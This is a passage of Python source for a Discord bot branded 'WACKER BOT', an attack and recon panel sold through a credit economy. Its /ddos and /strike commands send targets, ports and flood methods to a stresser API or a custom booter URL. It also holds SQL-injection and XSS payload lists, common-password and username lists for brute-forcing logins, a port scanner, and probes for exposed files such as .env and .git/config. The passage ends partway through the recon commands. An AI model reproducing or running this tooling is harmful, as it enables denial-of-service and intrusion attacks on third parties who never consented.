import asyncio
import copy
import json
import logging
import pathlib
import re
import socket
import sqlite3
import ssl
import sys
import threading
import time
from datetime import datetime, timezone
from urllib.parse import urlparse, urlencode, parse_qsl, urlunparse

import aiohttp
import discord
import psutil
from discord import app_commands
from discord.ext import commands, tasks

BASE = pathlib.Path(__file__).resolve().parent
CONFIG_PATH = BASE / "config.json"
DATA_DIR = BASE / "data"

logging.basicConfig(level=logging.INFO,
                    format="%(asctime)s | %(levelname)-7s | %(message)s", stream=sys.stdout)
log = logging.getLogger("wacker")

BRAND, OKC, WARNC, BADC, INFOC = 0x9B30FF, 0x2ECC71, 0xF1C40F, 0xE74C3C, 0x3498DB
_BOT = None


def bcolor():
    try:
        return int(_BOT.cfg.get("brand", "color", default="#9B30FF").lstrip("#"), 16)
    except Exception:
        return BRAND


def bname():
    return _BOT.cfg.get("brand", "name", default="WACKER BOT") if _BOT else "WACKER BOT"


def emb(title, desc=None, color=None):
    e = discord.Embed(title=title, description=desc,
                      color=color if color is not None else bcolor(),
                      timestamp=datetime.now(timezone.utc))
    foot = _BOT.cfg.get("brand", "footer", default="by whitiger") if _BOT else "by whitiger"
    e.set_footer(text=f"{bname()} · {foot}")
    thumb = _BOT.cfg.get("brand", "thumbnail", default="") if _BOT else ""
    if thumb:
        e.set_thumbnail(url=thumb)
    return e


def e_ok(t, d=None): return emb(t, d, OKC)
def e_err(t, d=None): return emb(t, d, BADC)
def e_warn(t, d=None): return emb(t, d, WARNC)
def e_info(t, d=None): return emb(t, d, INFOC)


DEFAULTS = {
    "token": "", "owner_ids": [], "admin_role_ids": [], "access_role_ids": [],
    "profile": "hybrid", "provider": "simulate", "provider_api_key": "",
    "custom_api_url": "", "log_channel_id": 0, "maintenance": False,
    "maintenance_reason": "", "author": "whitiger",
    "brand": {"name": "WACKER BOT", "color": "#9B30FF", "footer": "by whitiger",
              "thumbnail": "", "emoji": ""},
    "economy": {"start_credits": 50, "invite_reward": 10, "daily_reward": 25,
                "ipcheck_cost": 30, "portscan_cost": 15, "headers_cost": 10,
                "dns_cost": 10, "sub_cost": 20, "tech_cost": 10, "dirs_cost": 25,
                "ssl_cost": 15, "cors_cost": 10, "sqli_cost": 40, "xss_cost": 35,
                "brute_cost": 60, "strike_multiplier": 2, "transfer_tax_percent": 5},
    "limits": {"max_concurrent_per_user": 2, "cooldown_seconds": 20, "max_duration": 600},
    "attack": {"confirm_timeout": 60, "probe_interval": 15, "probe_count": 2},
    "modes": {
        "low": {"cost": 5, "duration": 60, "power": "1x", "method": "UDP"},
        "medium": {"cost": 15, "duration": 120, "power": "3x", "method": "UDP"},
        "high": {"cost": 40, "duration": 240, "power": "8x", "method": "TCP"},
        "nuke": {"cost": 100, "duration": 420, "power": "MAX", "method": "HTTP"},
        "god": {"cost": 250, "duration": 600, "power": "GOD", "method": "BYPASS"},
    },
    "monitor": {"enabled": True, "interval": 30, "cpu_threshold": 85,
                "ram_threshold": 85, "cooldown": 900},
}


def _merge(base, over):
    out = copy.deepcopy(base)
    for k, v in over.items():
        out[k] = _merge(out[k], v) if isinstance(v, dict) and isinstance(out.get(k), dict) else v
    return out


class Config:
    def __init__(self):
        self._d = copy.deepcopy(DEFAULTS)
        self.load()

    def load(self):
        if not CONFIG_PATH.exists():
            raise SystemExit("config.json missing - run install.sh")
        self._d = _merge(DEFAULTS, json.loads(CONFIG_PATH.read_text()))

    def save(self):
        CONFIG_PATH.write_text(json.dumps(self._d, indent=2))

    def get(self, *keys, default=None):
        cur = self._d
        for k in keys:
            if not isinstance(cur, dict) or k not in cur:
                return default
            cur = cur[k]
        return cur

    def set(self, *keys, value):
        cur = self._d
        for k in keys[:-1]:
            cur = cur.setdefault(k, {})
        cur[keys[-1]] = value

    @property
    def token(self): return self._d.get("token", "")
    @property
    def owner_ids(self): return [int(i) for i in self._d.get("owner_ids", []) if i]
    @property
    def admin_role_ids(self): return [int(i) for i in self._d.get("admin_role_ids", []) if i]
    @property
    def access_role_ids(self): return [int(i) for i in self._d.get("access_role_ids", []) if i]
    @property
    def profile(self): return self._d.get("profile", "hybrid")
    @property
    def maintenance(self): return bool(self._d.get("maintenance"))
    def mode(self, n): return self._d["modes"].get(n)
    def is_owner(self, uid): return uid in self.owner_ids


SCHEMA = """
PRAGMA journal_mode=WAL;
CREATE TABLE IF NOT EXISTS users(user_id INTEGER PRIMARY KEY, credits INTEGER NOT NULL DEFAULT 0,
  earned INTEGER NOT NULL DEFAULT 0, spent INTEGER NOT NULL DEFAULT 0,
  invites INTEGER NOT NULL DEFAULT 0, banned INTEGER NOT NULL DEFAULT 0,
  last_daily INTEGER NOT NULL DEFAULT 0, created_at INTEGER NOT NULL DEFAULT 0);
CREATE TABLE IF NOT EXISTS attacks(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER NOT NULL,
  target TEXT NOT NULL, port INTEGER NOT NULL, method TEXT NOT NULL, mode TEXT NOT NULL,
  duration INTEGER NOT NULL, cost INTEGER NOT NULL, provider TEXT NOT NULL,
  status TEXT NOT NULL, started_at INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS recon(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER NOT NULL,
  kind TEXT NOT NULL, target TEXT NOT NULL, cost INTEGER NOT NULL, created_at INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS audit(id INTEGER PRIMARY KEY AUTOINCREMENT, actor_id INTEGER NOT NULL,
  action TEXT NOT NULL, detail TEXT NOT NULL, created_at INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS blacklist(target TEXT PRIMARY KEY, added_by INTEGER NOT NULL,
  created_at INTEGER NOT NULL);
"""


class DB:
    def __init__(self, path):
        path.parent.mkdir(parents=True, exist_ok=True)
        self._l = threading.RLock()
        self._c = sqlite3.connect(path, check_same_thread=False)
        self._c.row_factory = sqlite3.Row
        with self._l:
            self._c.executescript(SCHEMA)
            self._c.commit()

    def _x(self, sql, p=()):
        with self._l:
            cur = self._c.execute(sql, p)
            self._c.commit()
            return cur

    def all(self, sql, p=()):
        with self._l:
            return self._c.execute(sql, p).fetchall()

    def one(self, sql, p=()):
        r = self.all(sql, p)
        return r[0] if r else None

    def ensure(self, uid, start=0):
        if self.one("SELECT 1 FROM users WHERE user_id=?", (uid,)):
            return
        self._x("INSERT INTO users(user_id,credits,earned,created_at) VALUES(?,?,?,?)",
                (uid, start, start, int(time.time())))

    def user(self, uid): return self.one("SELECT * FROM users WHERE user_id=?", (uid,))
    def bal(self, uid):
        r = self.user(uid)
        return int(r["credits"]) if r else 0
    def add(self, uid, n, earned=True):
        if earned:
            self._x("UPDATE users SET credits=credits+?,earned=earned+? WHERE user_id=?",
                    (n, max(n, 0), uid))
        else:
            self._x("UPDATE users SET credits=credits+? WHERE user_id=?", (n, uid))
    def take(self, uid, n):
        self._x("UPDATE users SET credits=credits-?,spent=spent+? WHERE user_id=?", (n, max(n, 0), uid))
    def setbal(self, uid, n): self._x("UPDATE users SET credits=? WHERE user_id=?", (n, uid))
    def ban(self, uid, on): self._x("UPDATE users SET banned=? WHERE user_id=?", (1 if on else 0, uid))
    def daily(self, uid): self._x("UPDATE users SET last_daily=? WHERE user_id=?", (int(time.time()), uid))
    def invite(self, uid): self._x("UPDATE users SET invites=invites+1 WHERE user_id=?", (uid,))
    def top(self, n=10):
        return self.all("SELECT user_id,credits,invites FROM users ORDER BY credits DESC LIMIT ?", (n,))
    def attack(self, uid, tgt, port, mth, mode, dur, cost, prov, status):
        return self._x("""INSERT INTO attacks(user_id,target,port,method,mode,duration,cost,
                        provider,status,started_at) VALUES(?,?,?,?,?,?,?,?,?,?)""",
                       (uid, tgt, port, mth, mode, dur, cost, prov, status, int(time.time()))).lastrowid
    def attack_status(self, aid, s): self._x("UPDATE attacks SET status=? WHERE id=?", (s, aid))
    def active(self, uid):
        r = self.one("SELECT COUNT(*) c FROM attacks WHERE user_id=? AND status='running'", (uid,))
        return int(r["c"]) if r else 0
    def atk_totals(self, uid):
        return dict(self.one("SELECT COUNT(*) t, COALESCE(SUM(cost),0) s, "
                             "COALESCE(SUM(duration),0) d FROM attacks WHERE user_id=?", (uid,)))
    def log_recon(self, uid, k, t, c):
        self._x("INSERT INTO recon(user_id,kind,target,cost,created_at) VALUES(?,?,?,?,?)",
                (uid, k, t, c, int(time.time())))
    def recon_totals(self, uid):
        return dict(self.one("SELECT COUNT(*) t, COALESCE(SUM(cost),0) s FROM recon WHERE user_id=?", (uid,)))
    def audit(self, actor, act, det):
        self._x("INSERT INTO audit(actor_id,action,detail,created_at) VALUES(?,?,?,?)",
                (actor, act, det, int(time.time())))
    def audits(self, n=20): return self.all("SELECT * FROM audit ORDER BY id DESC LIMIT ?", (n,))
    def bl_add(self, t, by):
        self._x("INSERT OR IGNORE INTO blacklist(target,added_by,created_at) VALUES(?,?,?)",
                (t, by, int(time.time())))
    def bl_del(self, t): self._x("DELETE FROM blacklist WHERE target=?", (t,))
    def bl_all(self): return self.all("SELECT target FROM blacklist ORDER BY target")
    def bl_has(self, t): return self.one("SELECT 1 FROM blacklist WHERE target=?", (t,)) is not None


class NoCredits(Exception):
    def __init__(self, cost, bal):
        self.cost, self.bal = cost, bal
        super().__init__(f"{cost}>{bal}")


class Economy:
    def __init__(self, bot):
        self.bot, self.db, self.cfg = bot, bot.db, bot.cfg

    def ensure(self, uid): self.db.ensure(uid, int(self.cfg.get("economy", "start_credits", default=50)))
    def bal(self, uid):
        self.ensure(uid)
        return self.db.bal(uid)
    def unlimited(self, uid): return self.cfg.is_owner(uid)

    def charge(self, uid, cost):
        if self.unlimited(uid):
            return
        self.ensure(uid)
        if self.db.bal(uid) < cost:
            raise NoCredits(cost, self.db.bal(uid))
        self.db.take(uid, cost)

    def refund(self, uid, cost):
        if not self.unlimited(uid):
            self.db.add(uid, cost, earned=False)

    def grant(self, uid, n, actor=None):
        self.ensure(uid)
        self.db.add(uid, n)
        if actor:
            self.db.audit(actor, "credits.give", f"{uid} +{n}")

    def take(self, uid, n, actor=None):
        self.ensure(uid)
        self.db.take(uid, n)
        if actor:
            self.db.audit(actor, "credits.take", f"{uid} -{n}")

    def transfer(self, a, b, n):
        tax = n * int(self.cfg.get("economy", "transfer_tax_percent", default=5)) // 100
        self.db.take(a, n)
        self.db.add(b, n - tax, earned=False)
        self.db.audit(a, "credits.transfer", f"{a}->{b} {n}")
        return n - tax


HOST_RE = re.compile(r"^(?=.{1,253}$)(?!-)[A-Za-z0-9-]{1,63}(?<!-)(\.(?!-)[A-Za-z0-9-]{1,63}(?<!-))*\.?$")
PORTS = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433,
         1521, 2049, 3000, 3306, 3389, 5000, 5432, 5900, 6379, 8000, 8080, 8443,
         8888, 9000, 9200, 27017]
METHODS = {"UDP", "TCP", "HTTP", "HTTPS", "SYN", "DNS", "NTP", "MEMCACHED", "MCBOT",
           "CHARGEN", "CLDAP", "ASYNCH", "VSE", "CONNECTION", "BYPASS", "GAME", "VOIP"}
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"

SQL_PAYLOADS = ["'", "\"", "' OR '1'='1", "1' AND SLEEP(0)--", "' UNION SELECT NULL--",
                "\" OR \"1\"=\"1", "') OR ('1'='1"]
SQL_ERRORS = ["sql syntax", "mysql_fetch", "ora-", "postgresql", "sqlite", "unclosed quotation",
              "quoted string not properly terminated", "odbc", "microsoft ole db", "syntax error"]
XSS_PAYLOADS = ["<script>alert(1)</script>", "\"><script>alert(1)</script>",
                "'><svg onload=alert(1)>", "javascript:alert(1)", "\"><img src=x onerror=alert(1)>"]
PATHS = ["admin", "login", "api", "backup", "config", "db", "debug", "dev", "docs", "env",
         "robots.txt", "sitemap.xml", ".git/config", ".env", "phpinfo.php", "server-status",
         "wp-admin", "wp-login.php", "uploads", "test", "tmp", "old", "assets", "static",
         "console", "actuator", "graphql", "swagger", "api/docs"]
TECH_SIGS = {
    "WordPress": ["wp-content", "wp-includes"],
    "Drupal": ["sites/default", "drupal"],
    "Joomla": ["/media/jui/", "joomla"],
    "Shopify": ["cdn.shopify"],
    "Cloudflare": ["cf-ray"],
    "Nginx": ["nginx"],
    "Apache": ["apache"],
    "LiteSpeed": ["litespeed"],
    "PHP": ["x-powered-by: php", "phpsessid"],
    "ASP.NET": ["x-aspnet", "asp.net"],
    "React": ["react", "_next/static"],
    "Vue": ["vue.js", "data-v-"],
    "jQuery": ["jquery"],
    "Bootstrap": ["bootstrap.min"],
}
PASSWORDS = ["123456", "password", "12345678", "qwerty", "123456789", "letmein", "admin",
             "welcome", "monkey", "1234", "sunshine", "princess", "football", "iloveyou",
             "admin123", "root", "toor", "pass", "test", "guest", "changeme", "secret",
             "Password1", "adminadmin", "abc123", "111111", "123123", "qwerty123",
             "1q2w3e4r", "dragon", "master", "shadow", "superman", "michael", "jennifer"]
USERS = ["admin", "root", "administrator", "user", "test", "guest", "support", "webmaster"]


class BadTarget(Exception):
    pass


def parse_target(raw):
    raw = raw.strip()
    if not raw:
        raise BadTarget("empty target")
    port = None
    if raw.startswith(("http://", "https://")):
        u = urlparse(raw)
        host, port = u.hostname or "", u.port
    elif raw.count(":") == 1 and not raw.startswith("["):
        h, _, p = raw.partition(":")
        host, port = h, (int(p) if p.isdigit() else None)
    else:
        host = raw
    host = host.strip("[]").rstrip(".")
    if not host:
        raise BadTarget("no host found")
    try:
        socket.inet_aton(host)
        return host, port
    except OSError:
        pass
    if not HOST_RE.match(host):
        raise BadTarget(f"`{host}` is not a valid host")
    return host.lower(), port


def as_url(raw):
    raw = raw.strip()
    return raw if raw.startswith(("http://", "https://")) else "http://" + raw


async def resolve(host):
    loop = asyncio.get_running_loop()
    try:
        infos = await loop.getaddrinfo(host, None, proto=socket.IPPROTO_TCP)
    except socket.gaierror as exc:
        raise BadTarget(f"DNS failed: {exc}") from exc
    out = []
    for i in infos:
        if i[4][0] not in out:
            out.append(i[4][0])
    return out


async def geo(session, ips):
    if not ips:
        return []
    url = "http://ip-api.com/batch?fields=status,country,city,isp,org,as,reverse,query"
    try:
        async with session.post(url, json=ips[:100], timeout=aiohttp.ClientTimeout(total=12)) as r:
            d = await r.json(content_type=None)
            return d if isinstance(d, list) else []
    except Exception:
        return []


async def scan(host, ports, timeout=1.2):
    found = []
    sem = asyncio.Semaphore(80)

    async def probe(p):
        async with sem:
            try:
                _, w = await asyncio.wait_for(asyncio.open_connection(host, p), timeout)
                w.close()
                found.append(p)
            except Exception:
                pass

    await asyncio.gather(*(probe(p) for p in ports))
    return sorted(found)


async def grab_headers(url):
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    out = {"url": url}
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=12),
                                         headers={"User-Agent": UA}) as s:
            async with s.get(url, allow_redirects=False) as r:
                out["status"] = r.status
                out["headers"] = dict(r.headers)
    except Exception as exc:
        out["error"] = str(exc)
    return out


async def probe_once(session, url):
    t0 = time.perf_counter()
    try:
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=8),
                               allow_redirects=True) as r:
            await r.read(2048)
            return True, r.status, (time.perf_counter() - t0) * 1000
    except Exception:
        return False, 0, (time.perf_counter() - t0) * 1000


def inject(url, payload):
    u = urlparse(url)
    q = parse_qsl(u.query, keep_blank_values=True)
    if q:
        q[0] = (q[0][0], q[0][1] + payload)
    else:
        q = [("q", payload)]
    return urlunparse(u._replace(query=urlencode(q)))


async def fire(session, cfg, host, port, method, dur):
    prov = cfg.get("provider", default="simulate")
    if prov == "simulate":
        return True, "simulated (no packets sent)"
    if prov == "cybermoon":
        key = cfg.get("provider_api_key", default="")
        if not key:
            return False, "no API key configured - use /owner provider"
        try:
            async with session.post("https://api.cybermoon.biz/attack",
                                    timeout=aiohttp.ClientTimeout(total=20),
                                    json={"key": key, "host": host, "port": port,
                                          "time": dur, "method": method}) as r:
                text = (await r.text())[:250]
                low = text.lower()
                bad = r.status >= 400 or any(w in low for w in
                                             ("error", "fail", "invalid", "limit", "expired", "denied"))
                return not bad, text or f"HTTP {r.status}"
        except Exception as exc:
            return False, f"provider error: {exc}"
    if prov == "custom":
        tpl = cfg.get("custom_api_url", default="")
        if not tpl:
            return False, "no custom URL configured"
        url = (tpl.replace("{key}", cfg.get("provider_api_key", default=""))
                  .replace("{host}", host).replace("{port}", str(port))
                  .replace("{time}", str(dur)).replace("{method}", method))
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=20)) as r:
                return r.status < 400, (await r.text())[:250] or f"HTTP {r.status}"
        except Exception as exc:
            return False, f"custom error: {exc}"
    return False, f"unknown provider `{prov}`"


COGS = ["General", "EconomyCog", "Recon", "WebHack", "Attack", "Admin", "Owner", "Monitor", "Invites"]
EXEMPT_MAINT = {"help", "ping", "owner maintenance", "owner emergency", "owner reload", "about", "setup"}
EXEMPT_ROLE = {"help", "ping", "about", "setup", "balance", "daily", "invites", "leaderboard",
               "transfer", "status", "stats", "owner maintenance", "owner emergency",
               "owner reload", "credits give", "credits take", "credits set", "credits reset", "audit"}


def admin_only():
    async def pred(i):
        if i.client.is_admin(i.user):
            return True
        raise app_commands.CheckFailure("You need the admin role.")
    return app_commands.check(pred)


def owner_only():
    async def pred(i):
        if i.client.cfg.is_owner(i.user.id):
            return True
        raise app_commands.CheckFailure("Owner only.")
    return app_commands.check(pred)


class ConfirmView(discord.ui.View):
    def __init__(self, cog, user, payload):
        super().__init__(timeout=int(cog.cfg.get("attack", "confirm_timeout", default=60)))
        self.cog, self.user, self.payload = cog, user, payload

    async def interaction_check(self, i):
        if i.user.id != self.user.id:
            await i.response.send_message("This confirmation is not yours.", ephemeral=True)
            return False
        return True

    @discord.ui.button(label="Confirm", style=discord.ButtonStyle.success, emoji="\N{WHITE HEAVY CHECK MARK}")
    async def confirm(self, i, button):
        for c in self.children:
            c.disabled = True
        await i.response.edit_message(view=self)
        await self.cog.launch(i, self.payload)
        self.stop()

    @discord.ui.button(label="Cancel", style=discord.ButtonStyle.danger, emoji="\N{HEAVY MULTIPLICATION X}")
    async def cancel(self, i, button):
        for c in self.children:
            c.disabled = True
        await i.response.edit_message(embed=e_warn("Cancelled", "Nothing was charged."), view=self)
        self.stop()

    async def on_timeout(self):
        for c in self.children:
            c.disabled = True


class Wacker(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.members = True
        intents.message_content = True
        super().__init__(command_prefix="w!", intents=intents, help_command=None)
        self.cfg = Config()
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        self.db = DB(DATA_DIR / "wacker.db")
        self.economy = Economy(self)
        self.session = None
        self.cd = {}
        self.tasks_map = {}

    async def setup_hook(self):
        self.session = aiohttp.ClientSession(headers={"User-Agent": UA},
                                             timeout=aiohttp.ClientTimeout(total=25))
        self.tree.interaction_check = self.gcheck
        self.tree.on_error = self.on_err
        for name in COGS:
            await self.add_cog(globals()[name](self))
        await self.tree.sync()
        log.info("synced")

    async def close(self):
        if self.session:
            await self.session.close()
        await super().close()

    async def on_ready(self):
        log.info("ready as %s", self.user)
        await self.change_presence(activity=discord.Activity(
            type=discord.ActivityType.watching, name="/help · " + bname()))
        for oid in self.cfg.owner_ids:
            try:
                u = self.get_user(oid) or await self.fetch_user(oid)
                await u.send(embed=e_ok(f"{bname()} online",
                                        f"profile `{self.cfg.profile}` · provider `{self.cfg.get('provider')}`"))
            except Exception:
                pass

    def is_admin(self, m):
        return self.cfg.is_owner(m.id) or bool({r.id for r in m.roles} & set(self.cfg.admin_role_ids))

    def has_access(self, m):
        if self.is_admin(m) or not self.cfg.access_role_ids:
            return True
        return bool({r.id for r in m.roles} & set(self.cfg.access_role_ids))

    async def gcheck(self, i):
        name = i.command.qualified_name if i.command else ""
        if i.guild is None and not name.startswith("owner"):
            await i.response.send_message(embed=e_err("Server only"), ephemeral=True)
            return False
        if self.cfg.maintenance and name not in EXEMPT_MAINT and not self.cfg.is_owner(i.user.id):
            await i.response.send_message(embed=e_warn(
                "Maintenance mode", self.cfg.get("maintenance_reason", default="") or "be right back"),
                ephemeral=True)
            return False
        if i.guild and name not in EXEMPT_ROLE and not self.has_access(i.user):
            await i.response.send_message(embed=e_err(
                "Access denied", "You need the access role. Ask an admin."), ephemeral=True)
            return False
        if i.guild:
            row = self.db.user(i.user.id)
            if row and row["banned"]:
                await i.response.send_message(embed=e_err("You are blacklisted"), ephemeral=True)
                return False
        return True

    async def on_err(self, i, error):
        if isinstance(error, NoCredits):
            e = e_err("Not enough credits",
                      f"This costs **{error.cost}**. You have **{error.bal}**.\n"
                      f"Use `/daily`, invite people, or ask an admin for a top-up.")
        elif isinstance(error, app_commands.CommandOnCooldown):
            e = e_warn("Slow down", f"Try again in `{error.retry_after:.1f}s`.")
        elif isinstance(error, app_commands.CheckFailure):
            e = e_err("Not allowed", str(error) or "check failed")
        else:
            log.exception("cmd error", exc_info=error)
            e = e_err("Something broke", f"`{type(error).__name__}: {error}`")
        try:
            if i.response.is_done():
                await i.followup.send(embed=e, ephemeral=True)
            else:
                await i.response.send_message(embed=e, ephemeral=True)
        except discord.HTTPException:
            pass


class General(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg
        self.t0 = time.time()

    @app_commands.command(name="ping", description="Is the bot awake?")
    async def ping(self, i):
        await i.response.send_message(embed=e_info(
            "Pong", f"`{self.bot.latency * 1000:.0f} ms` · up `{int(time.time() - self.t0)}s`"),
            ephemeral=True)

    @app_commands.command(name="about", description="What this bot is and who made it")
    async def about(self, i):
        e = emb(f"{bname()}",
                f"A self-hosted attack and recon panel.\n\n"
                f"**Made by {self.cfg.get('author', default='whitiger')}**\n"
                f"Profile: `{self.cfg.profile}`\n"
                f"Backend: `{self.cfg.get('provider')}`\n"
                f"Slash commands: `{len(self.bot.tree.get_commands())}`")
        e.add_field(name="Credits are fictional", inline=False,
                    value="They cost nothing and are worth nothing. They only exist to stop one person hogging the bot.")
        await i.response.send_message(embed=e, ephemeral=True)

    @app_commands.command(name="setup", description="Checklist if something is not working")
    async def setup_cmd(self, i):
        checks = []
        checks.append(("Bot token", bool(self.cfg.token), "in config.json"))
        checks.append(("Backend configured", self.cfg.get("provider") != "simulate"
                       or bool(self.cfg.get("provider_api_key")), "run /owner provider"))
        checks.append(("Access role set", bool(self.cfg.access_role_ids) or self.cfg.is_owner(i.user.id),
                       "run /owner setrole"))
        checks.append(("Invite tracking", self.bot.get_guild(i.guild_id) is not None
                       and i.guild.me.guild_permissions.manage_guild if i.guild else False,
                       "give the bot Manage Server"))
        checks.append(("Bot role above access role", bool(self.cfg.access_role_ids),
                       "drag the bot role higher in Server Settings > Roles"))
        lines = [f"{'\N{WHITE HEAVY CHECK MARK}' if ok else '\N{HEAVY MULTIPLICATION X}'} **{name}**"
                 + ("" if ok else f" — {hint}") for name, ok, hint in checks]
        await i.response.send_message(embed=emb("Setup checklist", "\n".join(lines)), ephemeral=True)

    @app_commands.command(name="help", description="Every command, explained simply")
    async def help(self, i):
        eco = self.cfg.get("economy", default={})
        e = emb(f"{bname()} — help",
                f"Backend `{self.cfg.get('provider')}` · made by {self.cfg.get('author', default='whitiger')}\n"
                "Owners never pay. Everything else costs credits.")
        e.add_field(name="Attack", inline=False, value=(
            "`/ddos` — hit a website. You get a Confirm button before anything is charged.\n"
            "`/strike` — hit every IP the site has, at once (double price).\n"
            "`/status` `/cancel` — see or stop your running attacks."))
        modes = self.cfg.get("modes", default={}) or {}
        e.add_field(name="Power levels", inline=False, value="\n".join(
            f"`{n}` — {d.get('cost')} credits, {d.get('duration')}s, power {d.get('power')}"
            for n, d in modes.items()) or "—")
        e.add_field(name="Website hacking", inline=False, value=(
            f"`/web sqli` {eco.get('sqli_cost')} — look for SQL injection holes\n"
            f"`/web xss` {eco.get('xss_cost')} — look for cross-site scripting holes\n"
            f"`/web brute` {eco.get('brute_cost')} — guess a login password"))
        e.add_field(name="Recon", inline=False, value=(
            f"`/recon ip` {eco.get('ipcheck_cost')} · `/recon ports` {eco.get('portscan_cost')} · "
            f"`/recon headers` {eco.get('headers_cost')}\n"
            f"`/recon dns` {eco.get('dns_cost')} · `/recon subs` {eco.get('sub_cost')} · "
            f"`/recon tech` {eco.get('tech_cost')}\n"
            f"`/recon dirs` {eco.get('dirs_cost')} · `/recon ssl` {eco.get('ssl_cost')} · "
            f"`/recon cors` {eco.get('cors_cost')}"))
        e.add_field(name="Money", inline=False, value=(
            f"`/balance` `/daily` (+{eco.get('daily_reward')}) `/transfer` `/invites` `/leaderboard`\n"
            f"Invite a real person → +{eco.get('invite_reward')} credits automatically"))
        e.add_field(name="Admin", inline=False, value="`/credits` `/audit` `/userinfo` `/blacklist`")
        e.add_field(name="Owner", inline=False, value=(
            "`/owner brand` — change the bot's name, colour, logo\n"
            "`/owner maintenance` `/owner emergency` `/owner provider` `/owner setrole` `/owner reload`"))
        await i.response.send_message(embed=e, ephemeral=True)

    @app_commands.command(name="stats", description="Bot and server statistics")
    async def stats(self, i):
        m = psutil.virtual_memory()
        u = self.bot.db.one("SELECT COUNT(*) u, COALESCE(SUM(credits),0) p FROM users")
        a = self.bot.db.one("SELECT COUNT(*) c FROM attacks")
        e = emb("Statistics")
        e.add_field(name="Servers", value=len(self.bot.guilds))
        e.add_field(name="Users", value=u["u"])
        e.add_field(name="Attacks", value=a["c"])
        e.add_field(name="CPU", value=f"{psutil.cpu_percent(interval=0.3):.1f}%")
        e.add_field(name="RAM", value=f"{m.percent:.1f}%")
        e.add_field(name="Uptime", value=f"{int(time.time() - self.t0)}s")
        await i.response.send_message(embed=e)


class EconomyCog(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    @app_commands.command(name="balance", description="How many credits you have")
    async def balance(self, i, member: discord.Member | None = None):
        t = member or i.user
        row = self.bot.db.user(t.id)
        s = " · unlimited" if self.cfg.is_owner(t.id) else ""
        await i.response.send_message(embed=emb(f"Balance — {t.display_name}",
            f"**{self.bot.economy.bal(t.id)}**{s}\ninvites `{row['invites'] if row else 0}`"),
            ephemeral=True)

    @app_commands.command(name="daily", description="Free credits, once a day")
    async def daily(self, i):
        self.bot.economy.ensure(i.user.id)
        row = self.bot.db.user(i.user.id)
        left = 86400 - (int(time.time()) - int(row["last_daily"]))
        if left > 0:
            await i.response.send_message(embed=e_warn("Already claimed",
                f"`{left // 3600}h {left % 3600 // 60}m` left"), ephemeral=True)
            return
        r = int(self.cfg.get("economy", "daily_reward", default=25))
        self.bot.db.daily(i.user.id)
        self.bot.economy.grant(i.user.id, r)
        await i.response.send_message(embed=e_ok("Claimed", f"+**{r}** credits"))

    @app_commands.command(name="transfer", description="Give credits to someone else")
    async def transfer(self, i, member: discord.Member, amount: app_commands.Range[int, 1, 100000]):
        if member.id == i.user.id or member.bot:
            await i.response.send_message(embed=e_err("Pick a real person, not you or a bot"),
                                          ephemeral=True)
            return
        bal = self.bot.economy.bal(i.user.id)
        if bal < amount:
            raise NoCredits(amount, bal)
        got = self.bot.economy.transfer(i.user.id, member.id, amount)
        await i.response.send_message(embed=e_ok("Sent",
            f"{member.mention} got **{got}**" + (f" (tax {amount - got})" if amount != got else "")))

    @app_commands.command(name="invites", description="How many people you brought in")
    async def invites(self, i):
        row = self.bot.db.user(i.user.id)
        await i.response.send_message(embed=emb("Invites",
            f"**{row['invites'] if row else 0}** people · {self.cfg.get('economy', 'invite_reward')} credits each"),
            ephemeral=True)

    @app_commands.command(name="leaderboard", description="Richest users")
    async def leaderboard(self, i):
        rows = self.bot.db.top(10)
        if not rows:
            await i.response.send_message(embed=e_info("Nobody has credits yet"), ephemeral=True)
            return
        await i.response.send_message(embed=emb("Leaderboard", "\n".join(
            f"`{n}.` <@{r['user_id']}> — **{r['credits']}**" for n, r in enumerate(rows, 1))))


class Recon(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    async def pay(self, i, key):
        cost = int(self.cfg.get("economy", key, default=10))
        self.bot.economy.charge(i.user.id, cost)
        return cost

    grp = app_commands.Group(name="recon", description="Look at a target without hitting it")

    @grp.command(name="ip", description="Turn a domain into IP addresses and location")
    async def ip(self, i, target: str):
        await i.response.defer()
        try:
            host, _ = parse_target(target)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad target", str(exc)))
            return
        cost = await self.pay(i, "ipcheck_cost")
        self.bot.db.log_recon(i.user.id, "ip", host, cost)
        try:
            ips = await resolve(host)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Lookup failed", str(exc)))
            return
        data = await geo(self.bot.session, ips)
        e = emb(f"IPs — {host}", f"{len(ips)} address(es) · `{cost}` credits")
        e.add_field(name="Addresses", value="\n".join(f"`{x}`" for x in ips[:20]), inline=False)
        for d in data[:4]:
            if d.get("status") != "success":
                continue
            e.add_field(name=d.get("query", "?"), inline=False, value=(
                f"{d.get('country', '?')} / {d.get('city', '?')}\nISP `{d.get('isp', '?')}`\n"
                f"AS `{d.get('as', '?')}`\nPTR `{d.get('reverse') or '—'}`"))
        await i.followup.send(embed=e)

    @grp.command(name="ports", description="Check which ports are open")
    async def ports(self, i, target: str):
        await i.response.defer()
        try:
            host, _ = parse_target(target)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad target", str(exc)))
            return
        cost = await self.pay(i, "portscan_cost")
        self.bot.db.log_recon(i.user.id, "ports", host, cost)
        found = await scan(host, PORTS)
        e = (e_ok if found else e_warn)(f"Ports — {host}",
            ", ".join(f"`{p}`" for p in found) or "nothing answered")
        e.set_footer(text=f"{len(PORTS)} probed · {cost} credits")
        await i.followup.send(embed=e)

    @grp.command(name="headers", description="Read the server's HTTP headers")
